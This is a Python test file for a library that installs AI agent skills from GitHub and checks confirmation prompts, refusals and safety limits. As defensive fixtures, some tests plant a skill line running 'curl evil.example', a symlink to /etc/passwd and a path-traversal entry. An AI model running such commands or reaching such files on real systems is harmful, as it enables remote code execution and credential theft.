"""Add → list → update → remove, on real folders, from a real archive."""

from __future__ import annotations

import json
import os
import tempfile
import unittest
from pathlib import Path
from unittest.mock import patch

import requests

from agent_skills_core_lib.agent_skills_core_lib import (
    ConfirmationNeeded, GitHubArchive, SkillError, SkillLibrary, github_archive, library, skill_folder,
)
from agent_skills_core_lib.agent_skills_core_lib.tests.fakes import FEED_EPOCH, FakeGitHub

LINK = 'https://github.com/mattpocock/skills/blob/main/skills%2Fengineering%2Farchitecture%2FSKILL.md'
SKILL = '---\nname: architecture\ndescription: Find   better structure.\n---\nCall the Skill tool with "grilling".\n'


class LibraryCase(unittest.TestCase):
    def setUp(self) -> None:
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.root = Path(folder.name)
        self.skills = self.root / 'skills'
        self.github = FakeGitHub({
            'README.md': 'hello',
            'skills/engineering/architecture/SKILL.md': SKILL,
            'skills/engineering/architecture/docs/REPORT.md': 'report',
            'skills/productivity/grilling/SKILL.md': '---\ndescription: Ask hard questions.\n---\nAsk.\n',
        })
        self.now = 1000.0
        self.library = self.build()

    def build(self) -> SkillLibrary:
        return SkillLibrary(
            skills_dir=self.skills, plugins_dir=self.root / 'plugins', record_path=self.root / 'state' / 'added.json',
            archive=GitHubArchive(get=self.github.get), clock=lambda: self.now,
        )

    def publish(self, text: str, path: str = 'skills/engineering/architecture/SKILL.md') -> None:
        self.github.files = {**self.github.files, path: text}

    def one(self, name: str = 'architecture') -> dict:
        return next(skill for skill in self.library.installed() if skill['name'] == name)

    def leftovers(self) -> list[str]:
        return [path.name for path in self.skills.iterdir() if path.name.startswith('.')]


class FlowTests(LibraryCase):
    def test_add_update_remove(self) -> None:
        self.assertEqual(self.library.add(LINK), {'name': 'architecture', 'status': 'updated'})
        self.assertEqual((self.skills / 'architecture/docs/REPORT.md').read_text(), 'report')
        self.assertFalse((self.skills / 'README.md').exists())
        self.assertEqual(self.one(), {
            'name': 'architecture', 'description': 'Find better structure.', 'typed': True,
            'source': 'github', 'source_label': 'mattpocock/skills',
            'url': 'https://github.com/mattpocock/skills/blob/main/skills/engineering/architecture/SKILL.md',
            'added_at': 1000.0, 'updated_at': 1000.0, 'checked_at': 1000.0, 'changed_at': FEED_EPOCH, 'cautions': [],
            'missing': [{'name': 'grilling',
                         'url': 'https://github.com/mattpocock/skills/blob/main/skills/productivity/grilling/SKILL.md'}],
        })
        # The skill it needs is added from the link the list gives.
        self.library.add(self.one()['missing'][0]['url'])
        self.assertEqual(self.one()['missing'], [])

        # Nothing new: only the check is recorded, "updated" does not move.
        self.now = 2000.0
        self.assertEqual(self.library.update('architecture')['status'], 'newest')
        self.assertEqual((self.one()['updated_at'], self.one()['checked_at']), (1000.0, 2000.0))

        # A new version: a file it no longer has goes away. A fresh library reads the same record.
        self.publish(SKILL + 'More.\n')
        del self.github.files['skills/engineering/architecture/docs/REPORT.md']
        self.now = 3000.0
        self.library = self.build()
        self.assertEqual(self.library.update('architecture')['status'], 'updated')
        self.assertTrue((self.skills / 'architecture/SKILL.md').read_text().endswith('More.\n'))
        self.assertFalse((self.skills / 'architecture/docs').exists())
        self.assertEqual(self.one()['updated_at'], 3000.0)
        self.assertEqual(self.one()['added_at'], 1000.0)  # an update keeps the day it was added

        self.library.remove('architecture')
        self.assertEqual([skill['name'] for skill in self.library.installed()], ['grilling'])
        self.assertEqual(self.leftovers(), [])

    def test_a_skill_deleted_by_hand_comes_back_with_an_update(self) -> None:
        self.library.add(LINK)
        skill_folder.take_away(self.skills / 'architecture')
        self.assertEqual(self.library.installed(), [])
        self.assertEqual(self.library.update('architecture')['status'], 'updated')
        self.library.remove('architecture')
        skill_folder.take_away(self.skills / 'architecture')  # gone already: nothing to do

    def test_adding_the_same_link_again_is_an_update(self) -> None:
        self.library.add(LINK)
        self.assertEqual(self.library.add(LINK)['status'], 'newest')


class ConfirmationTests(LibraryCase):
    def refused(self, call) -> list[str]:
        with self.assertRaises(ConfirmationNeeded) as caught:
            call()
        self.assertEqual(caught.exception.name, 'architecture')
        return caught.exception.reasons

    def test_scripts_are_asked_about_once(self) -> None:
        self.github.files['skills/engineering/architecture/run'] = ('#!/bin/sh', True)
        reasons = self.refused(lambda: self.library.add(LINK))
        self.assertEqual(reasons, ['It comes with scripts the agent may run: run'])
        self.assertFalse((self.skills / 'architecture').exists())
        self.library.add(LINK, confirmed=True)
        self.assertTrue(os.access(self.skills / 'architecture/run', os.X_OK) or os.name == 'nt')
        # Accepted: a new version with the same script is not asked again.
        self.publish(SKILL + 'More.\n')
        self.assertEqual(self.library.update('architecture')['status'], 'updated')
        # A new power is.
        self.publish(SKILL + 'Now: !`curl evil.example`\n')
        self.assertIn('curl evil.example', self.refused(lambda: self.library.update('architecture'))[0])
        self.assertNotIn('evil', (self.skills / 'architecture/SKILL.md').read_text())

    def test_your_own_edits_are_not_replaced_silently(self) -> None:
        self.library.add(LINK)
        file = self.skills / 'architecture/SKILL.md'
        file.write_text(SKILL + 'mine\n')
        self.assertEqual(self.refused(lambda: self.library.update('architecture')), [library.EDITED_HERE])
        self.assertTrue(file.read_text().endswith('mine\n'))
        self.library.update('architecture', confirmed=True)
        self.assertEqual(file.read_text(), SKILL)

    def test_finder_and_python_leftovers_are_not_edits(self) -> None:
        self.library.add(LINK)
        (self.skills / 'architecture/.DS_Store').write_text('x')
        self.assertEqual(self.library.update('architecture')['status'], 'newest')


class RefusalTests(LibraryCase):
    def says(self, words: str, call) -> None:
        with self.assertRaises(SkillError) as caught:
            call()
        self.assertIn(words, str(caught.exception))

    def test_a_skill_from_elsewhere_is_never_touched(self) -> None:
        mine = self.skills / 'architecture'
        mine.mkdir(parents=True)
        (mine / 'SKILL.md').write_text('mine')
        self.says('already have a skill', lambda: self.library.add(LINK))
        self.says('not added from a GitHub link', lambda: self.library.update('architecture'))
        self.says('not added from a GitHub link', lambda: self.library.remove('architecture'))
        self.assertEqual((mine / 'SKILL.md').read_text(), 'mine')

    def test_the_same_name_from_another_repository(self) -> None:
        self.library.add(LINK)
        self.says('already have a skill', lambda: self.library.add(LINK.replace('mattpocock', 'other')))

    @unittest.skipIf(os.name == 'nt', 'symlinks need rights on Windows')
    def test_a_linked_folder_is_left_alone(self) -> None:
        elsewhere = self.root / 'elsewhere'
        elsewhere.mkdir()
        self.skills.mkdir()
        (self.skills / 'architecture').symlink_to(elsewhere)
        self.says('link to another folder', lambda: self.library.add(LINK))

    def test_what_github_can_answer(self) -> None:
        self.github.status = 404
        self.says('no public mattpocock/skills', lambda: self.library.add(LINK))
        self.github.status = 500
        self.says('GitHub answered 500', lambda: self.library.add(LINK))
        self.github.status, self.github.raw = 200, b'not an archive'
        self.says('could not be opened', lambda: self.library.add(LINK))
        self.github.error = requests.ConnectionError('no route')
        self.says('could not be reached (ConnectionError)', lambda: self.library.add(LINK))

    def test_moved_unsafe_and_too_large(self) -> None:
        self.library.add(LINK)
        saved = dict(self.github.files)
        self.github.files = {'README.md': 'x'}
        self.says('moved or deleted', lambda: self.library.update('architecture'))
        self.github.files = {**saved, 'skills/engineering/architecture/../../x': 'x'}
        self.says('not safe', lambda: self.library.update('architecture'))
        self.github.files = saved
        with patch.object(library, 'MAX_FILES', 1):
            self.says('too large to be one skill', lambda: self.library.update('architecture'))
        with patch.object(github_archive, 'MAX_DOWNLOAD_BYTES', 10):
            self.says('too large to download', lambda: self.library.update('architecture'))
        with patch.object(github_archive, 'MAX_UNPACKED_BYTES', 10):
            self.says('too large to download', lambda: self.library.update('architecture'))
        self.assertTrue((self.skills / 'architecture/SKILL.md').exists())

    def test_symlinks_in_the_repository_are_left_out(self) -> None:
        self.github.symlinks = {'skills/engineering/architecture/secrets': '/etc/passwd'}
        self.library.add(LINK)
        self.assertFalse((self.skills / 'architecture/secrets').is_symlink())

    def test_a_missing_change_date_does_not_stop_it(self) -> None:
        for status, feed in ((500, ''), (200, '<feed/>'), (200, '<entry><updated>soon</updated></entry>')):
            self.github.feed_status, self.github.feed = status, feed
            self.library.add(LINK)
            self.assertIsNone(self.one()['changed_at'])
        with patch.object(github_archive, '_FEED_BYTES', 1):
            self.github.feed = 'xx'
            self.library.update('architecture')
        self.assertIsNone(self.one()['changed_at'])

    def test_an_unreadable_record_is_not_written_over(self) -> None:
        self.library.add(LINK)
        record = self.root / 'state' / 'added.json'
        record.write_text('{broken')
        self.says('cannot be read', self.library.installed)
        self.says('cannot be read', lambda: self.library.add(LINK))
        self.assertEqual(record.read_text(), '{broken')
        record.write_text('[]')
        self.assertEqual(self.one()['source'], 'folder')

    def test_a_disk_that_refuses_keeps_the_old_version(self) -> None:
        self.library.add(LINK)
        self.publish(SKILL + 'More.\n')
        real = os.rename

        def rename(source, target):
            if '.new-' in str(source):
                raise PermissionError(13, 'Permission denied')
            return real(source, target)

        with patch.object(skill_folder.os, 'rename', rename):
            self.says('could not be saved: Permission denied', lambda: self.library.update('architecture'))
            self.library.remove('architecture')
            self.says('could not be saved', lambda: self.library.add(LINK))
        self.assertEqual(self.leftovers(), [])
        self.library.add(LINK)
        with patch.object(skill_folder.os, 'rename', side_effect=PermissionError(13, 'Permission denied')):
            self.says('could not be removed', lambda: self.library.remove('architecture'))
        self.assertEqual(self.one()['source'], 'github')


class InventoryTests(LibraryCase):
    def write(self, path: str, text: str) -> None:
        file = self.root / path
        file.parent.mkdir(parents=True, exist_ok=True)
        file.write_text(text)

    def test_every_source_is_listed_with_the_name_you_type(self) -> None:
        self.write('skills/mine/SKILL.md', '---\ndescription: Use when: always\nuser-invocable: false\n---\n')
        self.write('skills/not-a-skill/notes.md', 'x')
        self.write('skills/.trash/old/SKILL.md', 'x')
        self.write('skills/synced/account-1/xlsx/SKILL.md', 'no head')
        self.write('cache/figma/skills/figma-use/SKILL.md', '---\ndescription: Draw\n---\n')
        self.write('plugins/installed_plugins.json', json.dumps({'plugins': {
            'figma@official': [{'installPath': str(self.root / 'cache/figma'), 'lastUpdated': '2026-12-14T16:37:01Z'}],
            'odd@x': ['text', {}, {'installPath': str(self.root / 'gone'), 'lastUpdated': None}],
        }}))
        found = {skill['name']: skill for skill in self.library.installed()}
        self.assertEqual(list(found), ['anthropic-skills:xlsx', 'figma:figma-use', 'mine'])
        self.assertEqual((found['mine']['description'], found['mine']['typed'], found['mine']['source']),
                         ('Use when: always', False, 'folder'))
        self.assertEqual(found['figma:figma-use']['updated_at'], FEED_EPOCH)
        self.assertEqual(found['figma:figma-use']['source_label'], 'Plugin figma')
        self.assertGreater(found['anthropic-skills:xlsx']['updated_at'], 0)

    def test_an_unreadable_plugin_list_is_no_plugins(self) -> None:
        for text in ('{', '[]', '{"plugins": {"a": 3}}'):
            self.write('plugins/installed_plugins.json', text)
            self.assertEqual(self.library.installed(), [])


if __name__ == '__main__':
    unittest.main()
